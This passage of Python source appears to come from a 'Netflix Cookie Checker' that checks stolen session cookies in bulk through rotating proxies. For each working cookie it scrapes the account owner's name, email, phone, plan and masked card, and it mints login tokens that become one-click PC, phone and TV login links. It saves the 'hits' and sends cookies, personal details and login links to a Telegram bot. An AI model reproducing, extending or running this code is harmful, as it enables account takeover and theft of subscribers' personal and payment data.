        hold_meta.get("isUserOnHold") if isinstance(hold_meta, dict) else hold_meta,
        hold_meta.get("holdStatus") if isinstance(hold_meta, dict) else None,
        hold_meta.get("isOnHold") if isinstance(hold_meta, dict) else None,
        hold_meta.get("pastDue") if isinstance(hold_meta, dict) else None,
        growth_account.get("isUserOnHold"), growth_account.get("holdStatus"),
        growth_account.get("isOnHold"), growth_account.get("pastDue"), growth_account.get("isPastDue"),
    )
    info = {
        "accountOwnerName": decode_netflix_value(current_profile.get("name")),
        "email": decode_netflix_value(email_value),
        "countryOfSignup": decode_netflix_value(((growth_account.get("countryOfSignUp") or {}).get("code"))),
        "memberSince": decode_netflix_value(growth_account.get("memberSince")),
        "nextBillingDate": decode_netflix_value(next_billing.get("localDate") or next_billing.get("date")),
        "userGuid": decode_netflix_value(growth_account.get("ownerGuid") or current_profile.get("guid")),
        "showExtraMemberSection": "Yes" if "EXTRA_MEMBER" in feature_types else "No" if feature_types else None,
        "membershipStatus": decode_netflix_value(growth_account.get("membershipStatus")),
        "localizedPlanName": decode_netflix_value(current_plan.get("name") or next_plan.get("name")),
        "planPrice": _extract_price_value(current_plan) or _extract_price_value(next_plan),
        "paymentMethodType": decode_netflix_value(payment_logo or growth_account.get("payer")),
        "maskedCard": None,
        "phoneNumber": normalize_phone_number(phone_digits, phone_country_code),
        "videoQuality": decode_netflix_value(current_plan.get("videoQuality")),
        "holdStatus": hold_status,
        "emailVerified": format_boolean_label(email_verified),
        "phoneVerified": format_boolean_label(phone_verified_graphql),
        "profiles": ", ".join(profile_names) if profile_names else None,
    }
    if "Card" in payment_typename:
        info["paymentMethodType"] = "CC"
        if payment_display_text:
            info["maskedCard"] = payment_display_text
    elif payment_display_text and payment_logo is None and not re.fullmatch(r"\d{4}", payment_display_text):
        info["paymentMethodType"] = info["paymentMethodType"] or payment_display_text
    if not info["paymentMethodType"] and payment_methods and "Card" in payment_typename:
        info["paymentMethodType"] = "CC"
    return {k: v for k, v in info.items() if v not in (None, "", [], {})}

def extract_info(response_text):
    graphql_info = extract_info_from_graphql_payload(response_text)
    if has_complete_account_info(graphql_info):
        return graphql_info
    extracted = {
        "accountOwnerName": extract_first_match(response_text, [
            r'userInfo"\s*:\s*\{\s*"name"\s*:\s*"([^"]+)"', r'"accountOwnerName"\s*:\s*"([^"]+)"',
            r'"name"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"', r'"firstName"\s*:\s*"([^"]+)"']),
        "email": extract_first_match(response_text, [
            r'"emailAddress"\s*:\s*"([^"]+)"', r'"email"\s*:\s*"([^"]+)"', r'"loginId"\s*:\s*"([^"]+)"']),
        "countryOfSignup": extract_first_match(response_text, [r'"currentCountry"\s*:\s*"([^"]+)"', r'"countryOfSignup":\s*"([^"]+)"']),
        "memberSince": extract_first_match(response_text, [r'"memberSince":\s*"([^"]+)"']),
        "nextBillingDate": extract_first_match(response_text, [
            r'"GrowthNextBillingDate"\s*,\s*"date"\s*:\s*"([^"T]+)T', r'"nextBillingDate"\s*:\s*"([^"]+)"']),
        "userGuid": extract_first_match(response_text, [r'"userGuid":\s*"([^"]+)"']),
        "showExtraMemberSection": extract_bool_value(response_text, [
            r'"showExtraMemberSection"\s*:\s*(true|false)']),
        "membershipStatus": extract_first_match(response_text, [r'"membershipStatus":\s*"([^"]+)"']),
        "maxStreams": extract_first_match(response_text, [r'"maxStreams"\s*:\s*"?([^",}]+)"?']),
        "localizedPlanName": extract_first_match(response_text, [
            r'"localizedPlanName"\s*:\s*"([^"]+)"', r'"planName"\s*:\s*"([^"]+)"',
            r'"currentPlan"\s*:\s*\{[\s\S]*?"plan"\s*:\s*\{[\s\S]*?"name"\s*:\s*"([^"]+)"']),
        "planPrice": extract_first_match(response_text, [
            r'"formattedPlanPrice"\s*:\s*"([^"]+)"', r'"formattedPrice"\s*:\s*"([^"]+)"',
            r'"displayPrice"\s*:\s*"([^"]+)"', r'"planPrice"\s*:\s*"([^"]+)"']),
        "paymentMethodType": extract_first_match(response_text, [
            r'"paymentMethod"\s*:\s*"([^"]+)"', r'"paymentType"\s*:\s*"([^"]+)"']),
        "maskedCard": extract_first_match(response_text, [
            r'"paymentMethodLast4"\s*:\s*"([^"]+)"', r'"lastFour"\s*:\s*"([^"]+)"',
            r'"creditCardLast4"\s*:\s*"([^"]+)"', r'"maskedCard"\s*:\s*"([^"]+)"']),
        "phoneNumber": extract_first_match(response_text, [
            r'"phoneNumber"\s*:\s*"([^"]+)"', r'"mobilePhone"\s*:\s*"([^"]+)"']),
        "videoQuality": extract_first_match(response_text, [r'"videoQuality"\s*:\s*"([^"]+)"', r'"quality"\s*:\s*"([^"]+)"']),
        "holdStatus": extract_bool_value(response_text, [
            r'"holdStatus"\s*:\s*(true|false)', r'"isUserOnHold"\s*:\s*(true|false)',
            r'"isOnHold"\s*:\s*(true|false)', r'"pastDue"\s*:\s*(true|false)']),
        "emailVerified": extract_bool_value(response_text, [r'"emailVerified"\s*:\s*(true|false)']),
        "profiles": extract_profile_names(response_text),
    }
    extracted = merge_info(graphql_info, extracted)
    for key in ("paymentMethodType", "maskedCard", "holdStatus", "emailVerified", "phoneNumber",
                "countryOfSignup", "membershipStatus", "localizedPlanName"):
        extracted.setdefault(key, None)
    if extracted["holdStatus"] is None:
        status_key = normalize_plan_key(extracted.get("membershipStatus"))
        if status_key == "current_member":
            extracted["holdStatus"] = "No"
        elif any(t in status_key for t in ("hold", "past_due", "payment_retry", "paused", "suspend")):
            extracted["holdStatus"] = "Yes"
    if extracted["emailVerified"] is None and extracted.get("email"):
        extracted["emailVerified"] = "Yes"
    extracted["phoneDisplay"] = normalize_phone_number(extracted.get("phoneNumber"), extracted.get("countryOfSignup"))
    profiles = extracted.get("profiles")
    extracted["profileCount"] = len([n for n in profiles.split(", ") if n]) if profiles else None
    extracted["profilesDisplay"] = profiles
    return extracted

def normalize_plan_key(plan_name):
    if not plan_name:
        return "unknown"
    simplified = "".join(c for c in unicodedata.normalize("NFKD", plan_name) if not unicodedata.combining(c))
    return re.sub(r"[^\w]+", "_", simplified.lower(), flags=re.UNICODE).strip("_") or "unknown"

def _int_or_none(value):
    cleaned = decode_netflix_value(value)
    if cleaned is None:
        return None
    try:
        return int(str(cleaned).strip())
    except Exception:
        match = re.search(r"\d+", str(cleaned))
        return int(match.group(0)) if match else None

PLAN_ALIASES = {
    "premium": {"premium", "premium_extra_member", "extra_member_premium", "cao_cap", "cao_cap_plan", "ozel", "premium_plan"},
    "standard_with_ads": {"standard_with_ads", "standardwithads", "standard_with_adverts", "standard_avec_pub",
                          "standard_avec_publicite", "standard_con_pubblicita", "standard_abo_mit_werbung"},
    "standard": {"standard", "estandar", "standart", "standar", "padrao", "standardowy", "norma"},
    "basic": {"basic", "basic_with_ads", "basico", "basique", "basis", "temel", "podstawowy", "base", "essentiel", "asas"},
    "mobile": {"ponsel", "mobile", "seluler", "movil"},
}

def derive_plan_info(info, is_subscribed):
    raw_plan = decode_netflix_value(info.get("localizedPlanName"))
    raw_quality = decode_netflix_value(info.get("videoQuality"))
    streams = _int_or_none(info.get("maxStreams"))
    if not is_subscribed and not raw_plan:
        return "free", "Free"
    normalized = normalize_plan_key(raw_plan) if raw_plan else ""
    for canonical, aliases in PLAN_ALIASES.items():
        if normalized in aliases:
            return canonical, get_canonical_output_label(canonical)
    if streams is not None:
        quality_norm = normalize_plan_key(raw_quality) if raw_quality else ""
        if streams >= 4 or quality_norm in {"uhd", "ultra_hd", "4k"}:
            return "premium", "Premium"
        if streams >= 2 or quality_norm in {"hd", "full_hd"}:
            return "standard", "Standard"
        if streams == 1:
            return ("mobile", "Mobile") if normalized in {"ponsel", "mobile"} else ("basic", "Basic")
    if raw_plan:
        return normalize_plan_key(raw_plan), raw_plan
    return ("free", "Free") if not is_subscribed else ("unknown", "Unknown")

def is_extra_member_account(info):
    if not isinstance(info, dict):
        return False
    flag = decode_netflix_value(info.get("isExtraMemberAccount"))
    if flag:
        lowered = flag.strip().lower()
        if lowered in {"yes", "true", "1"}:
            return True
        if lowered in {"no", "false", "0"}:
            return False
    markers = ("extra member", "miembro extra", "suscriptor extra", "membro extra", "assinante extra",
               "abbonato extra", "abonne supplementaire", "abonent extra", "abonado extra", "ekstra uye",
               "额外成员", "額外成員", "추가 회원")
    for value in (decode_netflix_value(info.get("localizedPlanName")) or "",
                  decode_netflix_value(info.get("membershipStatus")) or ""):
        lowered = value.lower()
        normalized = normalize_plan_key(value).replace("_", " ")
        if any(m in lowered for m in markers) or "extra member" in normalized:
            return True
    return False

def is_subscribed_account(info):
    return normalize_plan_key((info or {}).get("membershipStatus")) == "current_member" or is_extra_member_account(info)

def is_on_hold_account(info):
    hold = format_boolean_label((info or {}).get("holdStatus"))
    if hold is not None:
        return hold == "Yes"
    return any(t in normalize_plan_key((info or {}).get("membershipStatus"))
               for t in ("hold", "past_due", "payment_retry", "paused", "suspend"))

def derive_output_plan_bucket(info, is_subscribed):
    plan_key, plan_name = derive_plan_info(info, is_subscribed)
    folder_label = get_canonical_output_label(plan_key)
    if is_subscribed and is_extra_member_account(info):
        label = get_canonical_output_label("extra_member_premium")
        return "extra_member_premium", label, label
    return plan_key, folder_label, plan_name or folder_label

def create_nftoken(cookie_dict, attempts=1):
    netflix_id = decode_netflix_value(cookie_dict.get("NetflixId"))
    if not netflix_id:
        return None, "missing cookie"
    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"
    last_error = "nftoken error"
    for _ in range(max(1, attempts)):
        try:
            response = requests.get(NFTOKEN_API_URL, params=NFTOKEN_QUERY_PARAMS, headers=headers, timeout=30, verify=False)
            if response.status_code != 200:
                last_error = f"nftoken http {response.status_code}"
                continue
            token_data = ((((response.json().get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {})
            token = decode_netflix_value(token_data.get("token"))
            if token:
                return {"token": token, "expires_at_utc": get_nftoken_expiry_utc(token_data.get("expires"))}, None
            last_error = "nftoken empty"
        except requests.exceptions.Timeout:
            last_error = "nftoken timeout"
        except Exception:
            last_error = "nftoken error"
    return None, last_error

def get_nftoken_mode(config):
    raw = config.get("nftoken", False)
    if isinstance(raw, bool):
        return "both" if raw else "false"
    mode = str(raw).strip().lower()
    if mode in {"false", "off", "none", "disabled", "0"}:
        return "false"
    if mode in {"pc", "desktop"}:
        return "pc"
    if mode in {"mobile", "phone"}:
        return "mobile"
    return "both"

def get_nftoken_expiry_utc(expires=None):
    normalized = decode_netflix_value(expires)
    if isinstance(normalized, str) and normalized.strip().isdigit():
        normalized = int(normalized.strip())
    if isinstance(normalized, (int, float)):
        try:
            timestamp = int(normalized)
            if len(str(abs(timestamp))) == 13:
                timestamp //= 1000
            return datetime.fromtimestamp(timestamp, tz=timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
        except Exception:
            pass
    return (datetime.utcnow() + timedelta(hours=1)).strftime("%Y-%m-%d %H:%M:%S UTC")

def has_usable_nftoken(nftoken_data):
    if not isinstance(nftoken_data, dict):
        return False
    token = decode_netflix_value(nftoken_data.get("token"))
    return bool(token) and str(token).strip().lower() not in {"unavailable", "unknown", "none", "null", "false"}

def normalize_output_value(value, unknown_fallback="UNKNOWN", na_when_false=False):
    cleaned = decode_netflix_value(value)
    if cleaned is None or cleaned == "":
        return unknown_fallback
    if str(cleaned).strip().lower() in {"false", "none", "null"}:
        return "N/A" if na_when_false else unknown_fallback
    return cleaned

def normalize_calendar_year(year):
    try:
        year = int(year)
    except Exception:
        return None
    return year - 543 if 2400 <= year <= 2700 else year

def parse_localized_date(cleaned):
    if not cleaned:
        return None
    for parser in ("%Y-%m-%d", "%Y-%m-%dT%H:%M:%S", "%Y-%m-%dT%H:%M:%S.%f", "%Y-%m-%dT%H:%M:%S.%f%z"):
        try:
            return datetime.strptime(cleaned, parser)
        except Exception:
            continue
    try:
        return datetime.fromisoformat(cleaned.replace("Z", "+00:00"))
    except Exception:
        pass
    match = re.search(r"(?P<year>\d{4})\s*[年년]\s*(?P<month>\d{1,2})\s*[月월](?:\s*(?P<day>\d{1,2})\s*[日일])?", cleaned)
    if match:
        try:
            year = normalize_calendar_year(match.group("year"))
            if year:
                return datetime(year, int(match.group("month")), int(match.group("day") or 1))
        except Exception:
            pass
    return None

def format_display_date(value):
    cleaned = decode_netflix_value(value)
    if not cleaned:
        return "UNKNOWN"
    parsed = parse_localized_date(cleaned)
    return parsed.strftime("%B %d, %Y").replace(" 0", " ") if parsed else cleaned

def format_member_since(value):
    cleaned = decode_netflix_value(value)
    if not cleaned:
        return "UNKNOWN"
    parsed = parse_localized_date(cleaned)
    return parsed.strftime("%B %Y") if parsed else cleaned

def normalize_phone_number(value, country_code=None):
    cleaned = decode_netflix_value(value)
    if not cleaned:
        return None
    if str(cleaned).startswith("+"):
        return cleaned
    digits = re.sub(r"\D+", "", str(cleaned))
    if not digits:
        return cleaned
    if (decode_netflix_value(country_code) or "").strip().upper() == "IN" and digits.startswith("0") and len(digits) >= 10:
        return f"+91{digits.lstrip('0')}"
    return cleaned

def country_code_to_flag(country_code):
    raw = (decode_netflix_value(country_code) or "").strip().upper()
    if not raw:
        return ""
    mapping = {"PHL": "PH", "IND": "IN", "BHR": "BH", "BRA": "BR", "USA": "US", "GBR": "GB",
               "JPN": "JP", "KOR": "KR", "IDN": "ID", "MYS": "MY", "SGP": "SG", "THA": "TH",
               "VNM": "VN", "ARE": "AE", "SAU": "SA", "QAT": "QA", "KWT": "KW", "OMN": "OM",
               "CAN": "CA", "AUS": "AU", "PHILIPPINES": "PH", "INDIA": "IN", "BRAZIL": "BR",
               "SINGAPORE": "SG", "MALAYSIA": "MY", "INDONESIA": "ID", "THAILAND": "TH",
               "UNITED STATES": "US", "UNITED KINGDOM": "GB", "JAPAN": "JP", "SOUTH KOREA": "KR"}
    code = mapping.get(raw, raw)
    if len(code) == 2 and code.isalpha():
        return "".join(chr(127397 + ord(c)) for c in code)
    return ""

def format_country_with_flag(country_value, unknown_fallback="UNKNOWN"):
    country = normalize_output_value(country_value, unknown_fallback=unknown_fallback)
    flag = country_code_to_flag(country)
    return f"{country} {flag}" if flag else country

def build_account_detail_lines(config, info, is_subscribed, use_emojis=False, include_country_flag=True):
    txt_fields = config.get("txt_fields", {})
    free_hidden = {"member_since", "next_billing", "payment_method", "card", "phone", "quality",
                   "max_streams", "plan_price", "extra_members", "membership_status"}
    _, plan_label = derive_plan_info(info, is_subscribed)
    values = {
        "name": normalize_output_value(info.get("accountOwnerName")),
        "email": normalize_output_value(info.get("email")),
        "country": format_country_with_flag(info.get("countryOfSignup")) if include_country_flag else normalize_output_value(info.get("countryOfSignup")),
        "plan": normalize_output_value(plan_label),
        "member_since": format_member_since(info.get("memberSince")),
        "next_billing": format_display_date(info.get("nextBillingDate")),
        "payment_method": normalize_output_value(info.get("paymentMethodType"), na_when_false=True),
        "card": normalize_output_value(info.get("maskedCard"), "N/A", True),
        "phone": normalize_output_value(info.get("phoneDisplay")),
        "quality": normalize_output_value(info.get("videoQuality")),
        "max_streams": normalize_output_value((info.get("maxStreams") or "").rstrip("}")),
        "plan_price": normalize_output_value(info.get("planPrice"), "N/A"),
        "hold_status": normalize_output_value(info.get("holdStatus")),
        "extra_members": normalize_output_value(info.get("showExtraMemberSection")),
        "email_verified": normalize_output_value(info.get("emailVerified")),
        "membership_status": normalize_output_value(info.get("membershipStatus")),
        "profiles": normalize_output_value(info.get("profilesDisplay")),
        "user_guid": normalize_output_value(info.get("userGuid")),
    }
    labels = [("name", "Name"), ("email", "Email"), ("country", "Country"), ("plan", "Plan"),
              ("member_since", "Member Since"), ("next_billing", "Next Billing"), ("payment_method", "Payment"),
              ("card", "Card"), ("phone", "Phone"), ("quality", "Quality"), ("max_streams", "Streams"),
              ("plan_price", "Price"), ("hold_status", "Hold Status"), ("extra_members", "Extra Member"),
              ("email_verified", "Email Verified"), ("membership_status", "Membership Status"),
              ("profiles", "Profiles"), ("user_guid", "User GUID")]
    lines = []
    for key, label in labels:
        if not is_subscribed and key in free_hidden:
            continue
        if key == "card" and str(values.get("payment_method", "")).upper() != "CC":
            continue
        if key == "extra_members" and values.get(key) != "Yes":
            continue
        if key == "hold_status" and values.get(key) not in {"Yes", "No"}:
            continue
        if txt_fields.get(key, True):
            rendered = f"Profiles ({info['profileCount']})" if key == "profiles" and info.get("profileCount") else label
            lines.append(f"{rendered}: {values[key]}")
    return lines

def format_cookie_file(info, cookie_content, config, is_subscribed, nftoken_data=None):
    """Hit file = cookie block only."""
    return (cookie_content or "").strip() + "\n"

def build_telegram_inline_keyboard(nftoken_data, nftoken_mode):
    if not has_usable_nftoken(nftoken_data):
        return None
    token = nftoken_data.get("token")
    if nftoken_mode == "pc":
        return {"inline_keyboard": [[{"text": "🖥️ PC Login", "url": f"https://www.netflix.com/login?nftoken={token}"}]]}
    if nftoken_mode == "mobile":
        return {"inline_keyboard": [[{"text": "📱 Phone Login", "url": f"https://www.netflix.com/unsupported?nftoken={token}"}]]}
    return {"inline_keyboard": [
        [{"text": "📱 Phone Login", "url": f"https://www.netflix.com/unsupported?nftoken={token}"},
         {"text": "🖥️ PC Login", "url": f"https://www.netflix.com/login?nftoken={token}"}],
        [{"text": "📺 TV Login", "url": f"https://www.netflix.com/tv8?nftoken={token}"}],
    ]}

def build_telegram_full_message(config, info, is_subscribed, output_filename, nftoken_data=None, use_emojis=True):
    if not is_subscribed:
        return "FREE account (not sent)", None
    _, plan_label = derive_plan_info(info, is_subscribed)
    country = normalize_output_value(info.get("countryOfSignup")) or "UNKNOWN"
    flag = country_code_to_flag(country)

    def fmt(value, default="N/A"):
        v = normalize_output_value(value, unknown_fallback=default, na_when_false=True)
        return v if v not in (None, "N/A", "UNKNOWN") else default

    card = fmt(info.get("maskedCard"), "")
    payment = fmt(info.get("paymentMethodType"), "N/A")
    card_display = f" •••• {card[-4:]}" if payment.upper() == "CC" and card and card != "N/A" else f" ({payment})" if payment not in ("N/A", "Unknown") else ""
    lines = [
        f"<b>✨ {plan_label.upper()} ACCOUNT ACCESS</b>",
        "━━━━━━━━━━━━━━━━━━",
        f"<blockquote><i>👤 <b>User:</b> <code>{fmt(info.get('accountOwnerName'), 'Unknown')}</code></i></blockquote>",
        f"<blockquote><i>🚩 <b>Country:</b> {country} {flag}</i></blockquote>",
        f"<blockquote><i>💳 <b>Plan:</b> <code>{plan_label}</code></i></blockquote>",
        f"<blockquote><i>💰 <b>Price:</b> <code>{fmt(info.get('planPrice'))}</code></i></blockquote>",
        f"<blockquote><i>📅 <b>Created:</b> {format_member_since(info.get('memberSince'))}</i></blockquote>",
        f"<blockquote><i>⏳ <b>Expiry:</b> {format_display_date(info.get('nextBillingDate'))}</i></blockquote>",
        f"<blockquote><i>💳 <b>Method:</b> {payment}{card_display}</i></blockquote>",
        f"<blockquote><i>🎬 <b>Quality:</b> <code>{fmt(info.get('videoQuality'), 'Unknown')}</code></i></blockquote>",
        f"<blockquote><i>📱 <b>Screens:</b> {fmt(info.get('maxStreams'), '?')}</i></blockquote>",
        f"<blockquote><i>👥 <b>Profiles:</b> {fmt(info.get('profilesDisplay'), 'None')}</i></blockquote>",
        f"<blockquote><i>🟢 <b>Status:</b> {'❌ No (On Hold)' if is_on_hold_account(info) else '✅ Yes'}</i></blockquote>",
        "━━━━━━━━━━━━━━━━━━",
    ]
    keyboard = build_telegram_inline_keyboard(nftoken_data, get_nftoken_mode(config))
    return "\n".join(lines), keyboard

def send_telegram(bot_token, chat_id, message_text, file_name=None, file_content=None, reply_markup=None):
    if not bot_token or not chat_id:
        return
    try:
        if file_name and file_content:
            data = {"chat_id": chat_id, "caption": message_text, "parse_mode": "HTML"}
            if reply_markup:
                data["reply_markup"] = json.dumps(reply_markup)
            requests.post(f"https://api.telegram.org/bot{bot_token}/sendDocument",
                          data=data, files={"document": (file_name, file_content.encode("utf-8"), "text/plain")}, timeout=20)
        else:
            payload = {"chat_id": chat_id, "text": message_text, "parse_mode": "HTML", "disable_web_page_preview": True}
            if reply_markup:
                payload["reply_markup"] = json.dumps(reply_markup)
            requests.post(f"https://api.telegram.org/bot{bot_token}/sendMessage", json=payload, timeout=20)
    except Exception:
        pass

def send_notifications(config, info, is_subscribed, output_filename, formatted_cookie, raw_cookie_content, nftoken_data=None):
    if not is_subscribed:
        return
    telegram_cfg = config.get("notifications", {}).get("telegram", {})
    if not telegram_cfg.get("enabled"):
        return
    plan_key, _ = derive_plan_info(info, is_subscribed)
    if not is_plan_allowed_for_notifications(telegram_cfg, plan_key):
        return
    msg, keyboard = build_telegram_full_message(config, info, is_subscribed, output_filename, nftoken_data)
    send_telegram(telegram_cfg.get("bot_token", ""), telegram_cfg.get("chat_id", ""), msg,
                  output_filename, formatted_cookie, reply_markup=keyboard)

def get_timestamp_folder():
    return datetime.now().strftime('%Y%m%d_%H%M%S')

def is_active_subscription(info):
    parsed = parse_localized_date(info.get('nextBillingDate'))
    return bool(parsed) and parsed.date() > datetime.now().date()

def get_account_page(session, proxy=None, request_timeout=20, fallback_account_page=True):
    """Returns (text, status, info, reason). reason is None on success."""
    endpoints = list(ACCOUNT_ENDPOINTS)
    if fallback_account_page:
        endpoints.append("https://www.netflix.com/browse")
    last = ("", None, None, "no response")
    for url in endpoints:
        try:
            response = session.get(url, headers=ACCOUNT_HEADERS, proxies=proxy,
                                   timeout=request_timeout, allow_redirects=True)
        except requests.exceptions.Timeout:
            last = ("", None, None, "timeout")
            continue
        except requests.exceptions.ProxyError:
            last = ("", None, None, "proxy error")
            continue
        except requests.exceptions.SSLError:
            last = ("", None, None, "ssl error")
            continue
        except Exception:
            last = ("", None, None, "connection error")
            continue

        final_url = response.url or ""
        if "/login" in final_url:
            return response.text, response.status_code, None, "cookies expired"
        if response.status_code != 200 or not response.text:
            last = (response.text, response.status_code, None, describe_http_error(response.status_code))
            continue

        info = extract_info(response.text)
        if info.get("countryOfSignup") and info.get("countryOfSignup") != "null":
            return response.text, response.status_code, info, None
        last = (response.text, response.status_code, info, "page without account data")
    return last

def describe_http_error(status_code):
    return {
        403: "http 403 (ip blocked)", 429: "http 429 (rate limited)", 500: "http 500",
        502: "http 502", 503: "http 503", 504: "http 504",
    }.get(status_code, f"http {status_code}" if status_code else "no status")

def print_status_message(status, cookie_file, country=None, plan=None, reason=None):
    codes = {"success": "\033[33m", "free": "\033[34m", "duplicate": "\033[35m", "failed": "\033[31m", "error": "\033[31m"}
    extra = f" [{' | '.join(x for x in (f'Country: {country}' if country else '', f'Plan: {plan}' if plan else '') if x)}]" if (country or plan) else ""
    reason_text = f" Reason: {reason}." if reason else ""
    label = {"success": "Login successful", "free": "Working, no subscription", "failed": "Login failed",
             "duplicate": "Duplicate", "error": "Error"}.get(status, "Error")
    print(f"> {codes.get(status, '')}{label} with {cookie_file}{extra}.{reason_text}\033[0m")

def render_fancy_dashboard(counts, plan_counts, plan_labels, cookies_left, cookies_total, colored=True,
                           start_time=None, last_hit_info=None, num_threads=30):
    processed = cookies_total - cookies_left
    percent = (processed / cookies_total) * 100 if cookies_total else 0
    filled = int(50 * percent / 100)
    bar = "█" * filled + "░" * (50 - filled)
    clear_screen()
    print("╔" + "═" * 98 + "╗")
    print("║ Netflix Cookie Checker" + " " * 75 + "║")
    print("╠" + "═" * 98 + "╣")
    print(f"║ {bar} {percent:.0f}%  ({processed}/{cookies_total})")
    print(f"║ hits={counts.get('hits', 0)} free={counts.get('free', 0)} dup={counts.get('duplicate', 0)} "
          f"bad={counts.get('bad', 0)} err={counts.get('errors', 0)}")
    if last_hit_info:
        print(f"║ last: {last_hit_info[:80]}")
    print("╚" + "═" * 98 + "╝")

def get_cookie_tasks_from_source(source_path):
    tasks = []
    if os.path.isfile(source_path):
        try:
            with open(source_path, "r", encoding="utf-8", errors="ignore") as f:
                content = f.read()
            bundles = extract_netflix_cookie_bundles(content)
            if not bundles:
                tasks.append({"kind": "missing_cookies", "cookie_file": os.path.basename(source_path), "cookie_path": source_path})
                return tasks
            for b in bundles:
                tasks.append({"kind": "bundle", "cookie_file": os.path.basename(source_path), "cookie_path": source_path,
                              "bundle": b, "bundle_file": build_bundle_filename(os.path.basename(source_path), b["index"], b["total"]),
                              "bundle_label": build_bundle_display_name(os.path.basename(source_path), b["index"], b["total"]),
                              "remove_source_during_result": b["total"] <= 1})
        except Exception:
            tasks.append({"kind": "read_error", "cookie_file": os.path.basename(source_path), "cookie_path": source_path})
        return tasks
    if os.path.isdir(source_path):
        for fname in os.listdir(source_path):
            if fname.lower().endswith((".txt", ".json")):
                tasks.extend(get_cookie_tasks_from_source(os.path.join(source_path, fname)))
    return tasks

def check_cookies(cookie_source, num_threads=30, config=None):
    global REASON_COUNTER
    config = config or copy.deepcopy(DEFAULT_CONFIG)
    create_base_folders()
    REASON_COUNTER = {}
    counts = {"hits": 0, "free": 0, "bad": 0, "duplicate": 0, "on_hold": 0, "errors": 0, "unknown": 0}
    plan_counts, plan_labels = {}, {}
    stop_requested = threading.Event()
    display_mode = str(config.get("display", {}).get("mode", "log")).lower()

    timestamp = get_timestamp_folder()
    base_output_dir = os.path.join("Results", f"Cookies_Method_{timestamp}")
    base_active_dir = os.path.join("Results", f"Active_Subscriptions_{timestamp}")
    os.makedirs(base_output_dir, exist_ok=True)
    os.makedirs(base_active_dir, exist_ok=True)

    proxies = load_proxies()
    performance_cfg = config.get("performance", {})
    retries_cfg = config.get("retries", {})
    max_retry_attempts = max(1, int(retries_cfg.get("error_proxy_attempts", 3) or 3))
    nftoken_retry_attempts = max(1, int(retries_cfg.get("nftoken_attempts", 1) or 1))
    request_timeout_seconds = max(5, int(performance_cfg.get("request_timeout_seconds", 20) or 20))
    fallback_account_page = bool(performance_cfg.get("fallback_account_page", True))
    nftoken_for_free = bool(performance_cfg.get("nftoken_for_free", False))
    retryable_status_codes = {403, 429, 500, 502, 503, 504}

    cookie_tasks = get_cookie_tasks_from_source(cookie_source)
    if not cookie_tasks:
        print("No valid cookie files found in the specified source.")
        return

    cookies_total = len(cookie_tasks)
    cookies_left = [cookies_total]
    task_queue = queue.Queue()
    for task in cookie_tasks:
        task_queue.put(task)

    start_time = datetime.now()
    last_hit_info = [None]
    last_hit_lock = threading.Lock()
    header_lock = threading.Lock()

    def update_title():
        set_console_title(f"left={cookies_left[0]}/{cookies_total} hits={counts['hits']} dup={counts['duplicate']}")

    def get_next_proxy(used):
        if not proxies:
            return None, None
        available = [i for i in range(len(proxies)) if i not in used] or list(range(len(proxies)))
        idx = random.choice(available)
        return proxies[idx], idx

    def handle_result(info, netscape_content, cookie_path, cookie_file, is_subscribed, cookie_dict, remove_source=True):
        email = decode_netflix_value(info.get("email"))
        country = decode_netflix_value(info.get("countryOfSignup")) or "Unknown"
        safe_country = re.sub(r'[<>:"/\\|?*]+', '_', country).strip() or "Unknown"
        safe_email = re.sub(r'[<>:"/\\|?*]+', '_', email) if email else f"user_{random.randint(1000, 9999)}"
        filename = f"{safe_country}_{safe_email}.txt"

        plan_key, plan_folder_label, _ = derive_output_plan_bucket(info, is_subscribed)
        account_on_hold = is_subscribed and is_on_hold_account(info)
        subfolder = ("On Hold" if account_on_hold else plan_folder_label) if is_subscribed else "Free"

        output_subdir = os.path.join(base_output_dir, subfolder)
        os.makedirs(output_subdir, exist_ok=True)
        output_path = os.path.join(output_subdir, filename)

        nftoken_data = None
        if get_nftoken_mode(config) != "false" and (is_subscribed or nftoken_for_free):
            nftoken_data, _ = create_nftoken(cookie_dict, nftoken_retry_attempts)
        formatted = format_cookie_file(info, netscape_content, config, is_subscribed, nftoken_data)
        write_text_file_safely(output_path, formatted)

        if RESULT_HOOK is not None:
            keep = True
            try:
                keep = RESULT_HOOK(info, output_path, nftoken_data, is_subscribed)
            except Exception:
                keep = True
            if keep is False:
                if remove_source and os.path.exists(cookie_path):
                    os.remove(cookie_path)
                return "duplicate", plan_key, plan_folder_label, account_on_hold

        if is_subscribed and is_active_subscription(info):
            active_subdir = os.path.join(base_active_dir, plan_folder_label)
            os.makedirs(active_subdir, exist_ok=True)
            write_text_file_safely(os.path.join(active_subdir, filename), formatted)

        if remove_source and os.path.exists(cookie_path):
            os.remove(cookie_path)

        send_notifications(config, info, is_subscribed, filename, formatted, netscape_content, nftoken_data)
        return ("success" if is_subscribed else "free"), plan_key, plan_folder_label, account_on_hold

    def record_result(result_type, cookie_label, plan_key=None, plan_name=None, result_reason=None,
                      result_country=None, result_on_hold=False, info=None):
        nonlocal last_hit_info
        with header_lock:
            if result_type == "success":
                counts["hits"] += 1
                if result_on_hold:
                    counts["on_hold"] += 1
                if plan_key:
                    plan_counts[plan_key] = plan_counts.get(plan_key, 0) + 1
                    plan_labels[plan_key] = plan_name or plan_key
            elif result_type == "free":
                counts["free"] += 1
                if plan_key:
                    plan_counts[plan_key] = plan_counts.get(plan_key, 0) + 1
            elif result_type == "failed":
                counts["bad"] += 1
            elif result_type == "duplicate":
                counts["duplicate"] += 1
            else:
                counts["errors"] += 1
            if result_reason:
                REASON_COUNTER[result_reason] = REASON_COUNTER.get(result_reason, 0) + 1
            cookies_left[0] -= 1
            update_title()
            if result_type in ("success", "free") and info:
                with last_hit_lock:
                    last_hit_info[0] = f"{normalize_output_value(info.get('email'))} | {result_country}"
            if display_mode == "simple":
                render_fancy_dashboard(counts, plan_counts, plan_labels, cookies_left[0], cookies_total,
                                       True, start_time, last_hit_info[0], num_threads)
            else:
                print_status_message(result_type if result_type in codes_supported else "error",
                                     cookie_label, result_country, plan_name, result_reason)

    codes_supported = {"success", "free", "failed", "duplicate", "error"}

    def process_task(task):
        kind = task.get("kind")
        cookie_file, cookie_path = task.get("cookie_file"), task.get("cookie_path")

        if kind == "read_error":
